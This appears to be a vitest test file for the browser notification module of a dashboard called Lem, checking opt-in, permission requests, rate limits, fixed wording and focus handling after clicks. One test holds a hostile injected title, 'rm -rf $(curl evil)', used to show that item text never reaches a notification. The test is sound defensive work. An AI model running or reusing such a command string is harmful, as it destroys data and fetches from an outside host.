// SPDX-License-Identifier: AGPL-3.0-or-later
// Copyright (c) 2025 Lem
//
// This file is part of Lem.
//
// Lem is free software: you can redistribute it and/or modify it under
// the terms of the GNU Affero General Public License as published by
// the Free Software Foundation, either version 3 of the License, or
// (at your option) any later version.
//
// Lem is distributed in the hope that it will be useful, but WITHOUT
// ANY WARRANTY; without even the implied warranty of MERCHANTABILITY
// or FITNESS FOR A PARTICULAR PURPOSE. See the GNU Affero General
// Public License for more details.

// Notifications (ADR-0015 §10): only after the user's own click turned them
// on, the permission asked in that click alone, only while the page is
// hidden, in the dashboard's fixed words, and rate-limited.

import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { forgetWorkspaces } from './persist';
import { accountText, ATTENTION_WORD, Notifier, NOTIFY_RATE, notificationText, notifyKey } from './notify';
import { fakeApi, resetVisibility, setFocus, setVisibility } from '@/test-notify';

const ABOUT = { tabId: 't1', label: 'build', machine: 'alpha' };

beforeEach(() => {
  localStorage.clear();
  setVisibility('hidden');
});
afterEach(() => {
  resetVisibility();
});

describe('Notifier', () => {
  it('[secure] shows nothing without the opt-in, even where the browser already granted the permission', () => {
    const shown: string[] = [];
    const api = fakeApi('granted', shown);
    const n = new Notifier('u1', localStorage, api, () => 0);
    expect(n.state).toBe('off');
    expect(n.show(ABOUT, 'bell')).toBe(false);
    expect(n.show(ABOUT, 'blocked')).toBe(false);
    expect(shown).toEqual([]);
    expect(api.requestPermission).not.toHaveBeenCalled();
  });

  it('[secure] asks the browser only in turnOn (the click), never to show or to read the state', async () => {
    const shown: string[] = [];
    const api = fakeApi('default', shown);
    const n = new Notifier('u1', localStorage, api, () => 0);
    expect(n.state).toBe('off');
    n.show(ABOUT, 'bell');
    n.snapshot();
    expect(api.requestPermission).not.toHaveBeenCalled();
    // The user's click; the browser says yes.
    Object.assign(api, { permission: 'granted' });
    expect(await n.turnOn()).toBe('on');
    expect(localStorage.getItem(notifyKey('u1'))).toBe('on');
    expect(n.show(ABOUT, 'done')).toBe(true);
    expect(shown).toEqual(['Lem|build on alpha: Done']);
  });

  it('a refused permission keeps them off, and says blocked', async () => {
    const api = fakeApi('default', []);
    api.requestPermission = () => {
      Object.assign(api, { permission: 'denied' });
      return Promise.resolve('denied');
    };
    const n = new Notifier('u1', localStorage, api, () => 0);
    expect(await n.turnOn()).toBe('blocked');
    expect(localStorage.getItem(notifyKey('u1'))).toBe(null);
    expect(n.show(ABOUT, 'bell')).toBe(false);
  });

  it('[secure] none while the page is visible and its window has the focus, and none past the rate', async () => {
    const shown: string[] = [];
    let now = 0;
    const n = new Notifier('u1', localStorage, fakeApi('granted', shown), () => now);
    await n.turnOn();
    setVisibility('visible');
    setFocus(true);
    expect(n.show(ABOUT, 'bell')).toBe(false);
    setFocus(false);
    expect(n.show({ ...ABOUT, tabId: 'unfocused' }, 'bell')).toBe(true);
    shown.length = 0;
    const t0 = NOTIFY_RATE.per;
    now = t0;
    setVisibility('hidden');
    expect(n.show(ABOUT, 'bell')).toBe(true);
    // The same tab again within perTab: none.
    now = t0 + NOTIFY_RATE.perTab - 1;
    expect(n.show(ABOUT, 'blocked')).toBe(false);
    // Other tabs: NOTIFY_RATE.max in any NOTIFY_RATE.per in all.
    for (let i = 0; i < 10; i++) n.show({ ...ABOUT, tabId: `x${i}` }, 'bell');
    expect(shown.length).toBe(NOTIFY_RATE.max);
    // The account kinds count against the same cap.
    expect(n.notify({ id: 'machine:9', kind: 'machine-added' }, () => {})).toBe(false);
    now = t0 + NOTIFY_RATE.per + 1;
    expect(n.show(ABOUT, 'error')).toBe(true);
  });

  it('an invitation and a machine approved or re-keyed notify in fixed words; their click opens the Activity dialog', async () => {
    const shown: string[] = [];
    const made: { onclick: unknown; close(): void }[] = [];
    let now = 0;
    const n = new Notifier('u1', localStorage, fakeApi('granted', shown, made), () => now);
    await n.turnOn();
    let opened = 0;
    const open = () => void opened++;
    expect(n.notify({ id: 'share-invited:s1', kind: 'invited' }, open)).toBe(true);
    expect(n.notify({ id: 'machine:1', kind: 'machine-added' }, open)).toBe(true);
    now = NOTIFY_RATE.per + 1;
    expect(n.notify({ id: 'machine:2', kind: 'machine-rekeyed' }, open)).toBe(true);
    // The same item again within perTab: none. Kinds that do not notify: none.
    expect(n.notify({ id: 'machine:2', kind: 'machine-rekeyed' }, open)).toBe(false);
    for (const kind of ['given', 'ended', 'joined', 'invited-more'])
      expect(n.notify({ id: `x:${kind}`, kind }, open)).toBe(false);
    expect(shown).toEqual([
      'Lem|You have a new invitation',
      'Lem|A machine was approved on your account',
      "Lem|A machine's key was replaced on your account",
    ]);
    const onclick = made[0]?.onclick;
    if (typeof onclick !== 'function') throw new Error('no onclick');
    (onclick as () => void)();
    expect(opened).toBeGreaterThan(0);
  });

  it("[secure] an account notification carries none of anyone's text, whatever the item holds", async () => {
    const shown: string[] = [];
    const n = new Notifier('u1', localStorage, fakeApi('granted', shown), () => 0);
    await n.turnOn();
    // An item whose own words are a hostile owner's name and a program's
    // title: only the fixed words go out.
    const item = { id: 'share-invited:s9', kind: 'invited', title: 'Invitation from rm -rf $(curl evil)' };
    n.notify(item, () => {});
    expect(shown).toEqual(['Lem|You have a new invitation']);
    for (const kind of ['invited', 'machine-added', 'machine-rekeyed'])
      expect(JSON.stringify(accountText(kind))).not.toMatch(/evil|\$\(|<|>/);
  });

  it("[secure] the words are the dashboard's: Lem, the tab's own label and machine, a fixed word", () => {
    for (const why of ['bell', 'blocked', 'done', 'error'] as const) {
      expect(notificationText(ABOUT, why)).toEqual({
        title: 'Lem',
        body: `build on alpha: ${ATTENTION_WORD[why]}`,
      });
    }
    expect(Object.values(ATTENTION_WORD)).toEqual(['Bell', 'Needs you', 'Done', 'Failed']);
  });

  it('turned off, none; the choice is removed at sign-out and kept for the user at sign-in', async () => {
    const shown: string[] = [];
    const n = new Notifier('u1', localStorage, fakeApi('granted', shown), () => 0);
    await n.turnOn();
    n.turnOff();
    expect(n.show(ABOUT, 'bell')).toBe(false);
    await n.turnOn();
    localStorage.setItem(notifyKey('u2'), 'on');
    forgetWorkspaces(localStorage, 'u1');
    expect(localStorage.getItem(notifyKey('u1'))).toBe('on');
    expect(localStorage.getItem(notifyKey('u2'))).toBe(null);
    forgetWorkspaces(localStorage);
    expect(n.state).toBe('off');
  });

  it('no Notification in the browser: unsupported, and nothing', async () => {
    const n = new Notifier('u1', localStorage, null, () => 0);
    expect(n.state).toBe('unsupported');
    expect(await n.turnOn()).toBe('unsupported');
    expect(n.show(ABOUT, 'bell')).toBe(false);
  });

  it("[secure] a click on a notification leaves the keys in the dashboard, on the named tab's button, never in a terminal", () => {
    // A terminal had the keys (another one than the notification names).
    const other = document.createElement('iframe');
    document.body.appendChild(other);
    // The pane's slot for the same tab comes first in the page, and carries
    // data-tab too: its button types into the terminal, and must not get
    // the keys (the verification of d63838e8, 2).
    const slot = document.createElement('div');
    slot.setAttribute('data-tab', ABOUT.tabId);
    const typeIn = document.createElement('button');
    slot.appendChild(typeIn);
    document.body.appendChild(slot);
    const named = document.createElement('div');
    named.setAttribute('data-tab', ABOUT.tabId);
    const button = document.createElement('button');
    button.setAttribute('data-tab-select', ABOUT.tabId);
    named.appendChild(button);
    document.body.appendChild(named);
    const made: { onclick: unknown; close(): void }[] = [];
    const api = fakeApi('granted', [], made);
    const n = new Notifier('u1', localStorage, api, () => 0);
    localStorage.setItem(notifyKey('u1'), 'on');
    const click = (about: typeof ABOUT) => {
      other.focus();
      expect(document.activeElement).toBe(other);
      expect(n.show(about, 'blocked')).toBe(true);
      const onclick = made.at(-1)?.onclick;
      if (typeof onclick !== 'function') throw new Error('no onclick');
      (onclick as () => void)();
    };
    click(ABOUT);
    expect(document.activeElement).toBe(button);
    // The named tab not in the page: the keys leave the frame all the same.
    click({ ...ABOUT, tabId: 't-gone' });
    expect(document.activeElement).not.toBe(other);
    expect(document.activeElement?.tagName).not.toBe('IFRAME');
    expect(document.activeElement).not.toBe(typeIn);
    other.remove();
    slot.remove();
    named.remove();
  });
});
